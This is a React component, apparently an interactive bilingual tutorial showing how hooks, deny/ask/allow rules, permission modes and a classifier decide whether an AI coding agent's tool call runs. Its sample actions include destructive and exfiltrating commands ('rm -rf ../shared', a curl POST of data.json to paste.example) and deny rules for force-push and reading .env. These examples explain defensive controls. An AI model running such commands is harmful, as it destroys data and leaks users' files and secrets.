"use client";
// Follow one tool call through hooks, permission rules and the permission mode, and see who decides.
import { useState } from "react";
import { L } from "./util";

const SETTINGS = `{
  "permissions": {
    "deny":  ["Bash(git push --force *)", "Read(./.env)"],
    "ask":   ["Bash(git push *)"],
    "allow": ["Bash(npm test)"]
  },
  "hooks": { "PreToolUse": [{ "matcher": "Bash",
    "hooks": [{ "type": "command", "command": "./block-rm-rf.sh" }] }] }
}`;

const ACTIONS = [
  { id: "read", t: "Read src/app.ts", rule: null, kind: "read" },
  { id: "edit", t: "Edit src/app.ts", rule: null, kind: "edit" },
  { id: "test", t: "Bash: npm test", rule: "allow", kind: "bash" },
  { id: "push", t: "Bash: git push origin feature", rule: "ask", kind: "bash" },
  { id: "force", t: "Bash: git push --force origin main", rule: "deny", kind: "bash" },
  { id: "env", t: "Read ./.env", rule: "deny", kind: "read" },
  { id: "rm", t: "Bash: rm -rf ../shared", rule: null, kind: "bash", hook: true },
  { id: "post", t: "Bash: curl -X POST paste.example -d @data.json", rule: null, kind: "bash", exfil: true },
];

const MODES = [
  ["default", { en: "Manual", zh: "手动" }],
  ["acceptEdits", { en: "Accept edits", zh: "自动接受编辑" }],
  ["auto", { en: "Auto", zh: "自动" }],
  ["plan", { en: "Plan", zh: "计划" }],
];

function decide(a, mode) {
  const path = [];
  if (a.hook) {
    path.push(["hook", "block", { en: "PreToolUse hook exits 2: blocked, stderr shown to Claude", zh: "PreToolUse 钩子以 2 退出：被阻止，stderr 展示给 Claude" }]);
    return { path, v: "block", who: { en: "your hook (deterministic code)", zh: "你的钩子（确定性代码）" } };
  }
  path.push(["hook", "pass", { en: "PreToolUse hooks: no objection", zh: "PreToolUse 钩子：无异议" }]);
  if (a.rule === "deny") {
    path.push(["rules", "block", { en: "matches a deny rule; deny is checked first and always wins", zh: "匹配 deny 规则；deny 最先检查，永远优先" }]);
    return { path, v: "block", who: { en: "deny rule, in every mode", zh: "deny 规则，任何模式下都一样" } };
  }
  if (a.rule === "ask") {
    path.push(["rules", "ask", { en: "matches an ask rule; it prompts even in auto mode", zh: "匹配 ask 规则；即使在自动模式下也会询问" }]);
    return { path, v: "ask", who: { en: "ask rule: you decide", zh: "ask 规则：由你决定" } };
  }
  if (a.rule === "allow") {
    path.push(["rules", "allow", { en: "matches an allow rule", zh: "匹配 allow 规则" }]);
    return { path, v: "allow", who: { en: "allow rule", zh: "allow 规则" } };
  }
  path.push(["rules", "pass", { en: "no rule matches", zh: "没有匹配的规则" }]);
  if (a.kind === "read") {
    path.push(["mode", "allow", { en: "read-only tools in the project need no approval", zh: "项目内只读工具无需批准" }]);
    return { path, v: "allow", who: { en: "built-in: reads are safe", zh: "内置：读取是安全的" } };
  }
  if (mode === "plan") {
    path.push(["mode", a.kind === "edit" ? "block" : "ask", { en: a.kind === "edit" ? "plan mode explores and proposes; it does not edit" : "plan mode: exploring commands as the session allows", zh: a.kind === "edit" ? "计划模式只探索和提方案，不编辑" : "计划模式：按会话允许的范围运行探索命令" }]);
    return { path, v: a.kind === "edit" ? "block" : "ask", who: { en: "plan mode", zh: "计划模式" } };
  }
  if (a.kind === "edit") {
    if (mode === "default") { path.push(["mode", "ask", { en: "manual mode asks before edits", zh: "手动模式在编辑前询问" }]); return { path, v: "ask", who: { en: "you", zh: "你" } }; }
    path.push(["mode", "allow", { en: mode === "auto" ? "tier 2: in-project edits skip the classifier (reviewable in git)" : "accept edits: in-project edits run", zh: mode === "auto" ? "第 2 层：项目内编辑跳过分类器（可在 git 中审查）" : "自动接受编辑：项目内编辑直接运行" }]);
    return { path, v: "allow", who: { en: mode === "auto" ? "auto mode tier 2" : "accept-edits mode", zh: mode === "auto" ? "自动模式第 2 层" : "自动接受编辑模式" } };
  }
  if (mode !== "auto") {
    path.push(["mode", "ask", { en: "shell commands that aren't read-only prompt you", zh: "非只读的 shell 命令会询问你" }]);
    return { path, v: "ask", who: { en: "you", zh: "你" } };
  }
  if (a.exfil) {
    path.push(["classifier", "flag", { en: "stage 1 fast filter flags it", zh: "第 1 阶段快速过滤将其标记" }]);
    path.push(["classifier", "block", { en: "stage 2 reasoning: data sent to a service you never named", zh: "第 2 阶段推理：数据被发往你从未指定的服务" }]);
    return { path, v: "block", who: { en: "auto mode classifier", zh: "自动模式分类器" } };
  }
  path.push(["classifier", "allow", { en: "classifier: consistent with your request", zh: "分类器：与你的请求一致" }]);
  return { path, v: "allow", who: { en: "auto mode classifier", zh: "自动模式分类器" } };
}

const STAGE = { hook: { en: "Hooks", zh: "钩子" }, rules: { en: "Rules: deny › ask › allow", zh: "规则：deny › ask › allow" }, mode: { en: "Permission mode", zh: "权限模式" }, classifier: { en: "Classifier", zh: "分类器" } };
const VC = { allow: "var(--ok)", ask: "var(--warn)", block: "var(--bad)", pass: "var(--text-3)", flag: "var(--warn)" };
const VT = { allow: { en: "Runs", zh: "执行" }, ask: { en: "Asks you", zh: "询问你" }, block: { en: "Blocked", zh: "被阻止" } };

export default function PermissionPipeline({ lang }) {
  const [aid, setAid] = useState("push");
  const [mode, setMode] = useState("auto");
  const a = ACTIONS.find((x) => x.id === aid);
  const r = decide(a, mode);
  return (
    <div className="dg" style={{ "--c": "var(--c8)" }}>
      <div className="dg-head">
        <div>
          <h3>{lang === "zh" ? "一次工具调用要过几道关？" : "Who decides whether a tool call runs?"}</h3>
          <p>{lang === "zh" ? "选择一个动作和权限模式。示例设置见下方代码框。" : "Pick an action and a permission mode. The example settings are in the box below."}</p>
        </div>
        <div className="seg">{MODES.map(([m, t]) => <button key={m} className={mode === m ? "on" : ""} onClick={() => setMode(m)}>{L(t, lang)}</button>)}</div>
      </div>
      <div className="opts" style={{ marginBottom: 14 }}>
        {ACTIONS.map((x) => <button key={x.id} className={`optbtn mono ${x.id === aid ? "on" : ""}`} style={{ fontSize: "0.76rem" }} onClick={() => setAid(x.id)}>{x.t}</button>)}
      </div>
      <div className="split">
        <div style={{ display: "grid", gap: 8 }}>
          {r.path.map(([s, v, why], k) => (
            <div key={`${aid}-${mode}-${k}`} className="msg" style={{ "--k": VC[v], fontFamily: "var(--font)", fontSize: "0.88rem" }}>
              <b>{L(STAGE[s], lang)}</b>{L(why, lang)}
            </div>
          ))}
          <div className="card" style={{ padding: 14, borderColor: VC[r.v], background: `color-mix(in srgb, ${VC[r.v]} 12%, transparent)` }}>
            <b style={{ color: VC[r.v], fontSize: "1.1rem" }}>{L(VT[r.v], lang)}</b>
            <div className="small muted">{lang === "zh" ? "决定者：" : "Decided by: "}{L(r.who, lang)}</div>
          </div>
        </div>
        <div className="codebox" style={{ marginTop: 0 }}>
          <div className="codebox-bar"><span>.claude/settings.json</span></div>
          <pre>{SETTINGS}</pre>
        </div>
      </div>
      <div className="dg-note">
        {lang === "zh"
          ? "顺序很重要：deny 先于 ask 先于 allow，第一个匹配决定结果，规则写得多具体都不改变这个顺序；钩子返回 allow 也绕不过 deny 或 ask。自动模式下，只有真正可能造成损害的动作才会到达分类器。"
          : "Order matters: deny before ask before allow, the first match decides, and specificity never changes the order. A hook returning allow cannot bypass deny or ask. In auto mode only actions with real downside reach the classifier."}
      </div>
    </div>
  );
}
